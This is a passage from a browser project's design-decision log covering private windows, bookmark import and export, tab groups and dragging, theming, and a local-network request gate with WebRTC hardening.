  windows never count as the window that keeps the session: closing the last _regular_
  window saves the session as it was.
- **Window menu:** on macOS the Window menu (`role: 'windowMenu'`) lists open windows;
  private ones carry "(Private)" in their title. Windows and Linux have no window list in
  the menu: the taskbar lists windows there.

**Rejected:** dragging tabs between windows (later); recreating the moved tab from its
history (it would reload and lose page state).

**Not done:** window bounds; tab drag between windows; Windows and Linux never run.

### D-049 — Private windows: one in-memory partition per private session, set up by the same function as regular browsing (2026-11-30)

**Context:** A private window needs storage that never reaches disk and protections that
can never drift from the regular session's.

**Decision:**

- Private tabs use `session.fromPartition('dainamo-private-<n>')` (no `persist:` prefix:
  in memory). All private windows open at the same time share one partition (as in Chrome).
  When the last private window closes, the session ends: its partition is cleared
  (`clearData`, `clearStorageData`, `clearCache`, `clearCodeCaches`, `clearAuthCache`,
  `clearHostResolverCache`) and the next private window uses `dainamo-private-<n+1>`.
  Rotating matters because Electron cannot clear everything a session holds (zoom levels,
  HSTS state); a fresh partition starts empty. The old, cleared in-memory session object
  stays in memory until the app quits (Electron cannot destroy a session).
- **One setup function:** `setupBrowsingSession()` (`src/main/app/browsing-session-setup.ts`)
  installs, on the regular and on each private session, the permission request, check and
  device handlers, the user agent, spell-check settings, the `dainamo://` page protocol,
  the internal request gate and the `will-download` handler. Its unit test asserts that
  both kinds install the same set, and a source-scanning test
  (`browsing-session-guard.test.ts`) fails if any other module hands the regular session
  to anything but `setupBrowsingSession`, opens a partition for anything but setting it up
  or clearing it, or installs session handlers (permissions, `will-download`,
  `webRequest`, protocols, user agent, spell check) outside the modules it uses. App-wide
  protections (`certificate-error`, client
  certificates, HTTP authentication, the navigation and window-open guards,
  `secureWebPreferences()`) already cover every session.
- Each private session gets its own download manager (memory repository), in-memory
  permission store and favicon loader, all dropped with the session.

**Rejected:** one private partition for the app's lifetime (zoom/HSTS would leak between
private sessions); a partition per private window (Chrome shares one across windows).

### D-050 — A private window shows only the new-tab and downloads pages; other internal pages open in a regular window (2026-11-30)

**Context:** Settings, history and bookmarks show and change the regular profile. Showing
them in a private window would mix the two, and history would show regular browsing in a
window the user thinks of as separate.

**Decision:** the private session's `dainamo://` handler serves only `newtab` and
`downloads` (`PRIVATE_INTERNAL_HOSTS`); any other host returns 404 there, whatever asks.
Opening settings, history or bookmarks from a private window (menu, shortcut, typed
address, link) opens it in the most recent regular window, creating one if needed; Show
Settings switches to that window's settings tab if it has one. The
private new-tab page explains what private mode does and does not do, and has no
customisation or AI controls. The private downloads page lists only that session's
downloads, with a note that the list is forgotten.

### D-051 — Nothing from a private window reaches disk, except downloaded files and bookmarks the user adds (2026-11-30)

**Decision:**

- **History, typed counts:** private windows get no history service at all (the guard is
  in the wiring, `index.ts`).
- **Favicons:** each private session has its own favicon loader with no store
  (`store: null`): it neither writes nor reads the profile's icon store, since serving a
  stored icon without fetching it would tell the site the visitor has been there before.
  Its memory (icons that failed) is dropped when the session ends.
- **Session restore:** private windows are never saved or restored. Their closed tabs go
  to a separate in-memory stack: reopen in a regular window never restores a private tab,
  and the stack is dropped with the private session.
- **Permissions:** decisions live in memory for the private session only; regular
  decisions are not inherited (a private window asks again).
- **Downloads:** the file is saved where the user chose (that is the point of a download);
  the list is in memory. A partial file left by a crash mid-download stays on disk. The
  file is still marked as downloaded from the internet, without its source: on Windows the
  Mark-of-the-Web keeps `ZoneId=3` and omits `HostUrl` (untested there); on macOS the
  quarantine attribute holds no URL and no "where from" is written (checked in e2e).
- **Suggestions:** from bookmarks and the window's own tabs, never history.
- **Bookmarks:** adding one from a private window is allowed and saved (the user asked).
- **Spelling:** "Add to Dictionary" is not offered in private windows (pages or the browser
  UI), and main refuses it there: it writes to the profile's dictionary and, on macOS, the
  user's system dictionary.
- **Logging:** the log file is on disk, so logs about private windows show `[private]`
  instead of page addresses and file names. Every logger a private window uses (tabs,
  window, suggestions, context menu, permissions, downloads, favicons) is wrapped in
  `privateLogger()`, which replaces values under address- and file-like keys at any depth,
  URLs and quoted file paths inside any string (the message and error messages included),
  and reduces Errors to name, scrubbed message and codes (Electron's load errors quote the
  full URL in their message and carry a `url` field). The app-wide certificate, sign-in and
  navigation-guard handlers use `urlForLogFrom()` (an in-memory session means private).
  For every window, the shared redaction now drops the query and fragment of any URL in a
  logged string, so the "logs never contain query strings" rule also holds for error
  messages (it did not before D4). The e2e test reads the log file after failed loads in
  both kinds of window.
- A visible "Private" badge in the toolbar, a darker surface and "(Private)" in the window
  title.

**Not done:** Chromium's own caches in memory are cleared, but the OS may page memory to
disk; nothing protects against that.

### D-052 — Default browser and links from other apps: http(s) only, into the most recent regular window (2026-11-30)

**Decision:**

- **Settings → Startup → Default browser** shows whether Dainamo is the default and a
  button. Channels `default-browser:get-status` / `make-default`, `internal:['settings']`
  only. By platform:
  - **macOS:** `isDefaultProtocolClient('http')` and `'https'`, read each time; "Make
    default" calls `setAsDefaultProtocolClient` for both.
  - **Windows (untested):** those calls use the user's `Software\Classes` keys, which
    Windows 10 and 11 ignore in favour of the choice in Settings, so they could report
    "default" while another browser opens links. The status is shown as unknown and the
    button, "Open Windows Settings", opens the fixed URL `ms-settings:defaultapps` with
    `shell.openExternal`; nothing is registered.
  - **Linux (untested):** Electron runs `xdg-settings`/`xdg-mime` synchronously on the
    main thread, so the status is read once and again only after "Make default"; a change
    made in the desktop's settings shows after a restart.
    Unpackaged runs (dev, e2e) never register: the button is disabled with an explanation
    and the handler refuses (registering would hand the user's links to a development copy
    of Electron). The OS may ask the user to confirm (macOS does), so the status is read
    again when the page becomes visible.
- **Packaging:** macOS `CFBundleURLTypes` (http, https) and `CFBundleDocumentTypes`
  (`public.html`, `public.xhtml`, role Viewer, rank Alternate: never takes HTML files
  over), which is what makes macOS list Dainamo as a browser; Linux desktop entry
  `MimeType=x-scheme-handler/http;x-scheme-handler/https`; `NSLocalNetworkUsageDescription`
  for the local network prompt. `npm run test:packaged` checks the macOS keys. Windows
  (NSIS registry entries) and Linux are **unverified**.
- **Incoming URLs:** `open-url` (macOS) is registered before `ready` and queued until the
  first window can open; command-line URLs at startup and in `second-instance` (Windows,
  Linux; listened to from the start, so a link sent while the app starts waits in the same
  queue) are read from argv (only arguments starting with `http://` or `https://`). Each
  event accepts at most 20 URLs, each at most 8192 characters, http(s) only, without
  credentials, and through the navigation policy; refusals are logged at debug with the
  reason only, never the URL. Accepted URLs open as new tabs in the most recent regular
  window (never a private one), or in a new window, which comes to the front.
- **`open-file`** (an HTML file opened with Dainamo on macOS) is refused and logged with
  the file extension only: tabs never load `file:` URLs.

**Not done:** Windows "Default apps" registration (NSIS registry capabilities) beyond what
electron-builder writes; opening local HTML files; Windows and Linux never run.

### D-053 — Bookmark folders: one tree under two fixed roots, existing bookmarks into "Other bookmarks" (2026-11-30)

**Context:** Phase 1 stored bookmarks in a table that already had `parent_id` and
`position` (003) but showed a flat list. D5 adds folders, a bookmarks bar and import.

**Decision:**

- **Chrome's model.** Migration 008 adds two root folders, "Bookmarks bar" (`root = 'bar'`)
  and "Other bookmarks" (`'other'`). They have no parent and cannot be renamed, moved or
  deleted. Every other row (a bookmark, or a folder: a row without a URL) has a folder as
  its parent. Triggers back this up (roots kept and fixed, the parent must be a folder,
  the kind is fixed); the repository enforces the rest in transactions: no cycles (a
  recursive ancestor query), depth ≤ 20 below a root, at most 100,000 nodes, dense
  positions per folder.
- **Existing bookmarks move into "Other bookmarks"**, in their old order (positions
  renumbered: Phase 1 left gaps). The bar starts empty, so turning it on does not show a
  crowded row. New bookmarks go to the bar (D-054).
- **Deleting a folder deletes its subtree** (`ON DELETE CASCADE` from 003, in one
  transaction that also shifts the siblings), so no row is ever orphaned. URLs that lose
  their last bookmark are released as before (D-029 favicon links), **in one batch per
  change**: history builds the set of saved pages once and forgets the icon links of all
  released pages in one transaction. Releasing them one at a time rebuilt that set per URL
  (a 5,000-bookmark folder took about 9 s of main-process time; a unit test now holds it
  under 1.5 s, and failed at about 16 s with the per-URL release restored).
- **Folders need a name:** creating or renaming a folder to a name that is empty once
  cleaned (D-058) is refused (`empty-name`). Bookmarks may have empty titles.
- **Queries stay indexed and bounded:** children through `bookmarks_parent_position` (003),
  the folder tree through a new partial index `bookmarks_folders` (folders only), D2's
  `searchRecent` through `created_at`, unchanged. The query plans are unit-tested.
- **The bookmarks page lists a folder a page at a time:** `bookmarks:list-folder {folderId,
offset}` returns at most 500 children from position `offset` (positions are dense, so
  the query seeks through the index) and the folder's total. The page shows 500 rows and
  "Show more" adds 500 more; it never renders a 100,000-row folder at once unless asked
  to, 500 rows per click.
- **IPC:** main validates every id. The tree errors (`not-found`, `not-a-folder`, `root`,
  `cycle`, `too-deep`, `too-many`, `empty-name`) become `invalid-request` with a user-safe message. The
  page's channels are for `dainamo://bookmarks` only; the browser UI gets the folder list
  (the star's picker), move (the star's folder) and the bar's channels (D-054).

**Rejected:** a separate folders table (two kinds of ids for drag and drop and moves);
putting old bookmarks on the bar; fractional positions (renumbering is cheap at these
sizes).

**Not done:** sorting, search inside the bookmarks page, multi-select, undo for deletes.
The folder tree on the bookmarks page (`bookmarks:get-folders`) is not paged: a profile
with tens of thousands of folders renders them all.

### D-054 — Bookmarks bar: off by default, opens bookmarks by id through main, native menus (2026-11-30)

**Decision:**

- **The setting `bookmarksBar.visible` shows it; default off,** so existing users get no
  new row of chrome uninvited. Cmd/Ctrl+Shift+B (command `toggle-bookmarks-bar`, also in
  the Bookmarks menu), Settings → Appearance and the bar's "Hide Bookmarks Bar" change it;
  every window follows (settings broadcast).
- **Layout:** a 32px row under the toolbar. The content area measures itself, so the tab
  view moves down when the bar appears (e2e-checked).
- **Main sends the bar's items** (`bookmarks:get-bar`, `bookmarks:bar-changed`): at most
  100 children of the bar root, with title, URL and the stored favicon (data URL), sent 50
  ms after the last bookmark change. The UI renders text only, truncated, and measures
  which items fit; the rest are behind "»".
- **Opening is by id:** `bookmarks:open {id, disposition}`. Main reads the URL, refuses
  folders and anything but http(s), and opens it in the sender's window. A click opens it
  in this tab, Cmd/Ctrl-click or a middle click in a background tab, Shift-click in a new
  tab.
- **Folders, "»" and right click open native menus** built in main (`Menu.popup`), which
  draw over the page without an overlay view. Menus are bounded: 500 entries per folder,
  8 levels and 3,000 entries in total, then "Show All in Bookmarks" (opens
  `dainamo://bookmarks/#folder=<id>`). Labels go through D1's `menuLabelText` (70
  characters). The item menu has Open, Open in New Tab, Edit…/Rename…, Delete (a native
  confirmation for a non-empty folder), Bookmark Manager and Hide Bookmarks Bar. Edit…
  asks the browser UI (`bookmarks:edit-request`) to show an editor bar (name, URL); main
  validates the result again.
- **The star's editor gets a folder picker.** New bookmarks go to the bar unless the user
  picked another folder in the editor. That choice is remembered (`bookmarks.lastFolder`,
  set only by moves from the browser UI) for the next new bookmark, falling back to the bar
  if the folder is gone.

- **Private windows (with D4):** the bar shows in private windows too, as in Chrome,
  because D-051 allows bookmarking there; the setting is the same for every window. Its
  items open through the private window's own `TabManager`, so pages load in that
  window's in-memory session (e2e-checked). The item editor (Edit…/Rename…) is a bar in
  the window it was asked from, like the star's editor. "Bookmark Manager" and "Show All
  in Bookmarks" open `dainamo://bookmarks` through the manager, whose `openElsewhere`
  sends it to the most recent regular window (D-050; e2e-checked). The bar's log
  messages for a private window go through `privateLogger`. The bookmarks page, import
  and export never run in a private window (its protocol does not serve that page).

**Rejected:** drawing folder menus in the DOM (the page view paints over it, D-020); an
overlay view like D-040 (more code and focus handling than native menus need); the bar
sending URLs (main would have to trust them).

**Not done:** drag and drop on the bar, arrow-key navigation between bar items (Tab works),
"Other bookmarks" on the bar. Windows and Linux were never run.

### D-055 — Pinned tabs and muting: main owns both; pinned tabs persist, mute does not (2026-11-30)

**Decision:**

- **Pinned tabs** are a set in the `TabManager`. Every order change goes through
  `pinnedFirst`, so pinned tabs are always the leftmost run, whatever index a move asks for.
  The strip only lets a tab be dragged within its own group, and main enforces it anyway.
  Pinning moves a tab to the end of the pinned run; unpinning moves it to the start of the
  others.
- **Pinned tabs are compact:** 40px, icon only, the title in the tooltip and `aria-label`,
  no close button. "Close Other Tabs" and "Close Tabs to the Right" skip them, as in Chrome.
  **Cmd/Ctrl+W closes a pinned tab**, as in Chrome (Firefox and Safari refuse); it reopens
  pinned. Cmd/Ctrl+1–8 count pinned tabs, which come first.
- **Persisted:** `session_tabs.pinned` (migration 008) restores them pinned, and the
  reopen-closed stack keeps the flag. The session signature includes it, so pinning saves
  the session.
- **Mute:** `tabs:set-muted {tabId, muted}` (browser UI only) and the tab menu's
  Mute/Unmute call `webContents.setAudioMuted`; the snapshot's `isMuted` is read back from
  `isAudioMuted()`. The speaker button shows on audible or muted tabs (a badge on pinned
  tabs, which use the menu). A restored tab that has not loaded yet keeps a Mute choice
  and applies it when it loads (e2e-checked). **Mute is per tab and not persisted:** a
  restored tab plays sound again. Chrome mutes per site; per-site muting is not built.
- **With D4's windows:** "Move Tab to New Window" keeps both: `release` hands over the
  pinned flag (a restored tab's mute choice too; a loaded tab's webContents keeps its own
  mute state) and `adoptMoved` re-pins the tab, so pinned tabs stay first in both windows
  (e2e-checked for a loaded tab). Private windows pin and mute like regular ones; their
  tabs are never saved, so nothing about them reaches `session_tabs`.

**Rejected:** a pinned flag kept by the renderer (main owns tab order); refusing Cmd/Ctrl+W
on pinned tabs (surprising for Chrome users).

**Not done:** tab groups and discarding (`MISSING_FEATURES.md`), per-site mute, pinning by
dragging a tab across the groups (only the menu pins and unpins).

### D-056 — Netscape bookmark HTML import and export: our own bounded tokenizer, web URLs only (2026-11-30)

**Context:** every browser exports bookmarks as a "Netscape bookmark file" (HTML). The file
is untrusted input, parsed in the main process.

**Decision:**

- **No DOM and no dependency.** `src/main/bookmarks/netscape-html.ts` is a small tokenizer.
  It reads tags (`<DT>`, `<H3>`, `<A HREF>`, `<DL>`, `</DL>`) and the text up to the next
  tag, in one linear pass. Bounds: 10 MB per file, 25,000 items, depth 18 below the import
  folder (20 in the tree), 1 MB per tag, 256 open lists, titles of 1,024 characters
  (cleaned as in D-058). Hostile 20 MB inputs of each kind tested still parse in under 5 s
  (unit-tested). Markup inside a title ends the title there; exporters escape titles, so
  real files are unaffected.
- **Parsing stays on the main process, so the limits are what bound the stall** (decided
  after review, 2026-12-01). Measured on an M-series Mac at the old limits (20 MB, 50,000
  items): up to about 0.35 s to parse HTML, 0.4 s for Chrome JSON of hostile shapes (a
  reviewer measured up to 1.3 s), and 0.3 s to insert 50,000 rows. At 10 MB and 25,000
  items: at most about 0.17 s to parse and 0.15 s to insert. A unit test imports the
  largest allowed file (10 MB, cut at 25,000 items) in under 1.5 s. Moving parsing into a
  `utilityProcess` was rejected for now: the insert stays on main anyway (SQLite lives
  there), and a new bundled entry would change the build and packaging checks for a
  one-off action the user starts and waits for. A Firefox export with `ICON` data can pass
  10 MB with a few thousand bookmarks; such files are refused with a message giving the
  limit. Revisit with Phase 5's move of heavy storage work off the main process.
- **Web URLs only.** Every HREF goes through `bookmarkUrlOf` (http(s), credentials
  dropped). `javascript:`, `data:`, `file:`, `place:`, `chrome:` and the rest are skipped
  and counted. `ICON` attributes are never kept. The bookmark service checks every imported
  URL again and refuses the whole import if one is not a normalised web URL (defence in
  depth; both layers were mutation-checked).
- **Encoding:** UTF-8, unless a BOM says UTF-16 or a `<META … charset=…>` names an encoding
  `TextDecoder` knows. Entities are decoded once.
- **Where imports go:** a new folder "Imported (YYYY-MM-DD)" at the end of the bookmarks
  bar, in one transaction, never merged into existing folders (no duplicate check).
- **Export** writes every bookmark: the bar as an `H3` with
  `PERSONAL_TOOLBAR_FOLDER="true"`, then "Other bookmarks" (even when empty, as Chrome
  does), everything HTML-escaped. It writes a temporary file next to the target and renames
  it over the target. Known effects: if the target is a symbolic link, the link is
  replaced by a regular file (its target is untouched); the new file gets default
  permissions and no extended attributes of the old one; a crash between the write and the
  rename leaves a hidden `.<name>.<random>.dainamo-tmp` file next to the target.
- **Paths come from native dialogs that main opens** (behind the dialog guard) for the
  window of the page that asked. The page never sends a path. Both channels are for
  `dainamo://bookmarks` only.

**Rejected:** `DOMParser` in a hidden renderer (a whole renderer for one file parse, with
HTML parsing semantics these files don't need); an npm parser (a new runtime dependency
for about 300 lines); merging imports into the user's folders.

**Not done:** duplicate detection; importing into a chosen folder. Windows and Linux were
never run.

### D-057 — Import from Google Chrome: explicit, read-only, by profile name (2026-11-30)

**Decision:**

- **Only on request**, from the bookmarks page's "Import from Chrome…". Nothing reads
  another browser's profile at startup.
- **Where:**
  - macOS: `~/Library/Application Support/Google/Chrome`. Verified with a fixture profile
    only, never against a real Chrome install.
  - Windows: `%LOCALAPPDATA%\Google\Chrome\User Data`. Documented, never run.
  - Linux: `$XDG_CONFIG_HOME/google-chrome` (default `~/.config`). Documented, never run.

  The home folder is looked up on each use.

- **Profiles** come from `Local State` (display names). Each must be a folder named
  `Default`, `Profile N` or `Guest Profile` that has a `Bookmarks` file; at most 50 are
  listed. The page sends one of those names, never a path, and main checks it against a
  fresh listing.
- **Read-only and bounded:** a file must be a regular file (checked before opening, so a
  FIFO or device is refused instead of blocking; opened non-blocking in case it is swapped
  in between), at most 10 MB, read until end of file and refused if it grows meanwhile.
  The JSON is walked with D-056's item and depth bounds and web-URL filter. Chrome's roots become
  folders ("Bookmarks bar", "Other bookmarks", "Mobile bookmarks", when not empty) inside
  "Imported from Chrome (YYYY-MM-DD)" on the bar.

**Rejected for now:** Firefox (`places.sqlite` is locked while Firefox runs and would need
a copy) and Safari (`~/Library/Safari/Bookmarks.plist` needs Full Disk Access and a
binary plist parser). History and password import are out of scope
(`MISSING_FEATURES.md`).

### D-058 — Untrusted bookmark text in menus, dialogs and pages (2026-11-30)

**Decision:** bookmark titles and URLs (typed by users, imported from files or from Chrome)
are untrusted strings everywhere they appear:

- native menus: through `menuLabelText` (invisible and bidi characters removed, whitespace
  collapsed, 70 characters, `&` doubled so it cannot set a mnemonic); the native delete
  confirmation uses `untrustedLine`;
- pages and the browser UI: React text only (no `dangerouslySetInnerHTML`), and favicons
  only as `data:` images that main produced;
- stored titles are cleaned when written (the star, the page, the bar's editor) and when
  imported (by the parsers, and again by the service): C0 and C1 controls, bidi controls
  (such as U+202E), zero-width characters and BOMs are removed with D1's `cleanText`,
  whitespace runs collapse to one space, and titles are cut to 1,024 UTF-16 code units
  without splitting a surrogate pair. Rows stored before this rule are cleaned again at
  display time only in native menus (`menuLabelText`).

**Rejected:** sanitizing once at import and trusting stored titles: the page and the star
editor write them too.

### D-059 — Light theme and "Match system" through `nativeTheme` and `prefers-color-scheme` (2026-12-01)

**Decision:** `appearance.theme` is `dark` (default), `light` or `system`. Main sets
`nativeTheme.themeSource` from it at startup and on every change (`src/main/app/theme.ts`).
Every renderer (the browser UI, internal pages, the suggestions overlay, prompt bars, find
bar, bookmarks bar, private windows and their new-tab page) defines its tokens on `:root`
for dark and again inside `@media (prefers-color-scheme: light)`, so they switch live
without IPC and paint the right theme from their first frame. Main repaints what CSS
cannot reach on `nativeTheme` `updated`: each window's `setBackgroundColor` and, on
Windows and Linux, `setTitleBarOverlay` colors; new internal-page tabs take their
background from the current theme. Native menus and dialogs follow `themeSource` by
themselves.

- **Light palette** (`theme.css`): warm off-white surfaces, near-black text, the accent
  darkened to `#a84e00` so it keeps WCAG AA (≥ 4.5:1) as text on every light surface; white
  on the accent is 5.35:1, the focus ring ≥ 3:1. Dialog shadows and backdrops became
  tokens (`shadow-overlay`, `bg-backdrop`); no component has a hard-coded color. Private
  windows keep their distinct (cooler) surfaces in both themes, and their native frame
  (background, title-bar overlay) uses them too (`PRIVATE_THEME_COLORS`).
- **Websites follow the theme:** `themeSource` also sets `prefers-color-scheme` for web
  content (e2e-checked), as in Chrome. There is no separate "force dark pages" option.

**Rejected:** an IPC broadcast of the effective theme to every surface (each renderer
would paint dark first and flash, and every new surface would need a channel), and a
`data-theme` attribute set per document (the same flash, and pages would disagree with
`prefers-color-scheme`).

**Not verified:** Windows and Linux (title-bar overlay colors, system appearance changes).

### D-060 — Local network access: one request gate per browsing session, a per-site permission (2026-12-01)

**Context:** Chromium's Private Network Access / Local Network Access checks are **not
enforced in Electron 45** (observed with a probe app: a public page's `fetch` to a
private address succeeded with no preflight and no prompt, whatever the feature flags).
macOS 15's own local-network prompt names the app, not the site, and appears only once.

**Decision:** a public website may reach loopback or the local network only after the user
allows that site (permission `local-network`, D-032's prompt bar, remembered per origin,
revocable in Settings → Privacy; private windows keep their answers in memory).

- **Classification** (`src/shared/security/local-network.ts`, pure): by host name or
  address literal. Loopback: `127/8`, `::1`, `localhost`, `*.localhost`. Local: RFC 1918,
  CGNAT `100.64/10`, link-local, `0/8`, multicast and reserved, IPv6 ULA, link-local,
  site-local and multicast, IPv4-mapped/compatible/translated and NAT64 (`64:ff9b::/96`)
  forms by their embedded IPv4, local-use NAT64 `64:ff9b:1::/48`, `.local`, `.internal`,
  `.lan`, `.home.arpa` and single-label names (trailing dots ignored). Everything else is
  public. Malformed IPv6 counts as local (fail closed).
- **The gate** (`local-network-policy.ts` pure, `local-network-gate.ts` glue): who asks is
  the request's initiator origin, classified directly. An **opaque initiator (`"null"`:
  sandboxed, `srcdoc` or `data:` frames) counts as public** and is refused without a
  prompt, whatever page it is in: a third-party frame on a local page (a development
  server) could otherwise create one and inherit the page's access. Only the PDF viewer's
  extension origin (D-047) counts as the tab's top-level page. A `file:` initiator counts
  as local, as in Chromium's LNA; tabs cannot open `file:` pages today (the tab manager
  refuses them, D-052), so this is unit-tested only.
- Public requester + non-public target: a stored allow passes, a stored block cancels;
  otherwise the tab prompts **at most once per page load per origin**. The triggering
  request waits for the answer; requests while the prompt shows, or after the page was
  already asked, are cancelled. If another permission prompt is showing in the tab, the
  tab answers `busy`: the request is cancelled but the origin is not marked as asked, so
  a later request can ask once that prompt is gone. A frame not on the top-level origin is
  refused without a prompt (D-032's iframe rule), as is a plain-http public top-level page
  (it cannot be asked, D-032) and a request without a tab (a service worker) unless
  allowed. Requests from `dainamo://` pages and browser-initiated requests are not gated.
  As with D-032, there is no embargo: a page dismissed (or blocked and then revoked) can
  ask again on its next page load.
- **One `onBeforeRequest` listener:** Electron keeps one per session, so
  `src/main/security/request-gate.ts` dispatches each request to D-013's internal gate
  (`dainamo:`) or the local network gate (http, https, ws, wss); a throwing gate cancels.
- **Tests:** `DAINAMO_E2E_PUBLIC_ORIGINS` (exact http(s) origins, at most 8) makes the
  gate treat a loopback fixture as public. It is read only when `!app.isPackaged`.

**Limits (documented in security.md):** classification is by name, not resolved address,
so a public name that resolves to a private address (DNS rebinding, or a public DNS record
for a LAN host) is not caught. Connections that may not pass through `onBeforeRequest`
(WebTransport over QUIC, `<link rel=preconnect>` opening a socket without a request) are
unverified; a preconnect carries no request data. A sandboxed or `srcdoc` frame of a
local page's own is refused too (the cost of the opaque-initiator rule). Rejected: learning addresses from `onResponseStarted.ip`
(too late to block, and a proxy's address would mark every host local) and resolving each
host first with `session.resolveHost` (a second lookup, racy against rebinding, slow on
every request).

**Rejected:** relying on Chromium's LNA (not enforced, D-060 context); blocking local
targets outright (breaks routers' setup pages and development servers that sites
legitimately call); asking on mouse events (`before-mouse-event` would run on every move).

### D-061 — Top-level navigations into the local network: GET allowed, other methods need an allow (2026-12-01)

**Decision:** typed addresses, bookmarks and other browser-initiated navigations to local
addresses are never gated. A top-level navigation that a public page starts (a link, a
redirect, `location.href`) is allowed when it is a GET or HEAD: the user sees where they
land, as with any link. A non-GET top-level navigation (a form POST to a router's admin
page, the classic CSRF) from a public page is cancelled without a prompt unless the site
already has a stored allow.

**Why not prompt for navigations:** Electron 45's `onBeforeRequest` carries no user-gesture
information, and the page is leaving, so a prompt would show over the wrong document.

**Consequence:** once a public page has sent the tab to a local page (say a router's admin
page), that page is local and its own requests are not gated. A cross-site scripting bug on
the router page therefore has full access to the local network, as it would in a browser
without LNA.

### D-062 — WebRTC: `default_public_interface_only` (2026-12-01)

**Decision:** every webContents gets `setWebRTCIPHandlingPolicy('default_public_interface_only')`
in hardening's `web-contents-created`. ICE uses only the default route's interface and
gathers no host candidates for private addresses, so pages cannot read the machine's LAN,
VPN or unique-local IPv6 addresses (Electron's default listed them all, observed).

**Trade-off:** peers on the same network without a STUN or TURN server cannot connect
directly (observed with a loopback test). Calls through STUN/TURN are expected to work as
in Chrome's equivalent policy but were not tested against a real service.

**Not covered:** the policy limits what a page learns, not where ICE sends. A page can
still add crafted remote candidates with LAN addresses and make WebRTC send STUN binding
requests there (probing whether a host answers); the request gate does not see them.

**Rejected:** `disable_non_proxied_udp` (breaks most calls), and leaving the default
(exposes local addresses to every site).

### D-063 — Window placement and the Window menu on Windows and Linux (2026-12-01)

**Decision:**

- **Saved with the session:** each regular window's normal bounds (`getNormalBounds`) and
  state (`normal`, `maximized`, `fullscreen`) go into `session_windows` (migration 009),
  written in the same transaction as its tabs, only while "Continue where you left off"
  is chosen. Private windows are never saved. Moves and resizes schedule the usual
  throttled save.
- **Restore** clamps to `screen.getAllDisplays()`: at least 480 × 360, at most the work
  area; a window is kept where it was if at least 160 px of it is visible horizontally
  and its 40 px title strip is inside a work area, otherwise it moves fully inside the
  display it overlaps most (or the nearest). Maximized and full-screen states are applied
  before the window is shown. Implausible stored values are skipped with a warning.
- **New windows** (Cmd/Ctrl+N, links from other apps) cascade 24 px from the most recently
  focused window, wrapping to the work area's top-left; after a maximized or full-screen
  window they take the default size.
- **Restore clamping, stacked displays:** a window whose title strip is inside any
  display's work area is kept, even when most of it is on another display.
- **Window menu (Windows and Linux):** after the tab commands, a checkbox item per open
  window (the focused one checked), at most 30, titles through D-058's `menuLabelText`.
  A private window is listed as "Private window N", never with its page title, because
  the application menu leaves the app (Linux global menus publish it over D-Bus). The
  menu is rebuilt at most every 200 ms and only when the list changed (window opened,
  focused, closed or retitled). macOS keeps its `windowMenu` role, which lists windows
  natively.
- **Reaching the menu on Windows and Linux:** the title bar is the browser UI's
  (`titleBarStyle: 'hidden'` with an overlay), so there is no native menu bar. A toolbar
  menu button (vertical ellipsis, Windows and Linux only) asks main to pop up the
  application menu (`window:show-app-menu`, browser UI only, anchor validated).

**Not done:** window size is not remembered when the session is not restored. Neither
placement nor the Window menu was run on Windows or Linux.

### D-064 — Tab groups live in main's strip model; pin by drag (2026-12-01)

**Decision:** each window's `TabManager` owns its groups in a pure `StripModel`
(`src/main/tabs/strip-model.ts`): order, pinned tabs, groups (name, one of 8 colours,
collapsed) and members. Invariants, enforced by every operation and re-checked by
`normalizeStrip`: pinned tabs come first and are never grouped (grouping a pinned tab
unpins it, pinning a grouped tab takes it out, as in Chrome); a group's tabs are contiguous;
a group with no tabs is gone. Group ids are process-wide so they never clash between
windows; a group moved to another window is made again there with a new id (same name,
colour and collapsed state). Reopened tabs of a closed group come back in one group (the
window maps the closed group's id to the one it made again). Collapsing hides a group's
tabs but never the active tab: collapsing the active tab's group first activates the
nearest tab outside it (or opens a new tab after it). Closing or moving a group never
activates one of its own tabs on the way (that would load a restored or discarded tab for
nothing): the successor comes from the other tabs, or there is none and the window closes
or moves. A tab opened from a grouped tab joins the group. Pin by drag (D5 left it out): a tab dropped
before a pinned tab is pinned, one dropped after an unpinned tab is unpinned, one dropped
at the boundary keeps its state. Groups are saved with the session (`session_tab_groups`,
`session_tabs.group_key`; private windows save nothing) and carried by reopen-closed-tab
(the tab rejoins its group, or the group is recreated). Colours are theme tokens
(`--group-*`, dark and light variants).

**Rejected:** groups as a renderer concern (main owns tab state, AGENTS.md); a group per
window index (ids would change when groups move between windows).

### D-065 — Dragging tabs between windows: main follows the pointer (2026-12-01)

**Decision:** Electron has no cross-window tab drag, and HTML drag and drop between
windows would hand tab data to page-reachable machinery. So: the browser UI drags along
its own strip (the item follows the pointer, a marker shows the drop, `tabs:move` /
`tab-groups:move` on release). Dragged 30 px above or below the strip, the item leaves it
(`tabs:drag-detach`); main then polls `screen.getCursorScreenPoint()` every 16 ms, finds
the topmost browser window under the pointer whose reported strip rectangle
(`tabs:set-strip-layout`, sent on every layout change) contains it, and tells that window
where to draw the marker (`tabs:drag-marker`). On release (`tabs:drag-drop`):

- over a strip of a window of the same kind: the tabs move there without reloading
  (D-048's `release`/`adoptMoved`) at the index under the pointer, and pin by drag applies
  there as within a strip (the tab lands where the marker was); dropped back on its own
  strip it is an ordinary move (windows are compared by their UI's webContents id, since
  the drag's view of a window is rebuilt on every poll);
- elsewhere: a new window of the same kind opens at the pointer with the tabs;
- when the drag carries **all** of a window's tabs (its last tab, or a group that is the
  whole window) and is dropped away from any strip, the window itself moves there, as in
  Chrome; dropped on another window's strip, the tabs move and the empty window closes.

Private and regular windows never trade tabs: such a strip is no target, so the drop opens
a new window of the source's kind, placed at the pointer but kept on a display (D-063's
clamping). Esc, a lost pointer capture, the source window closing or its UI crashing
cancel; a closing target just stops being a target; a drag still running after 2 minutes,
or one another window's drag replaces, is cancelled and its UI told (`tabs:drag-ended`). Drop rules (which index, which
group) are shared by main and the UI (`src/shared/tab-drop.ts`). The strip no longer
slides other tabs aside while dragging (D4's preview); a marker shows the drop instead,
the same within a window and across windows.

**Rejected:** native drag and drop (`webContents.startDrag` only drags files);
`BrowserWindow` per dragged tab following the pointer (heavy, flickers, and a window
moving under the pointer breaks hit-testing).

### D-066 — Discarding background tabs under memory pressure (2026-12-01)

**Decision:** while Settings → Performance "Free memory from inactive tabs" is on (default),
main checks memory every 30 s and when another tab is activated (at most every 2 s). Low
memory means less than min(3 % of RAM, 512 MB) **available**: `free` alone is misleading
on macOS and Linux, so macOS counts free + file-backed + purgeable memory and Linux uses
MemAvailable (`free` on Windows already is available memory). Measured on this 16 GB Mac
while idle: 556 MB free but 3.4 GB available, so `free` alone would have discarded tabs
on a healthy system. Each check discards one tab, the least recently activated across all
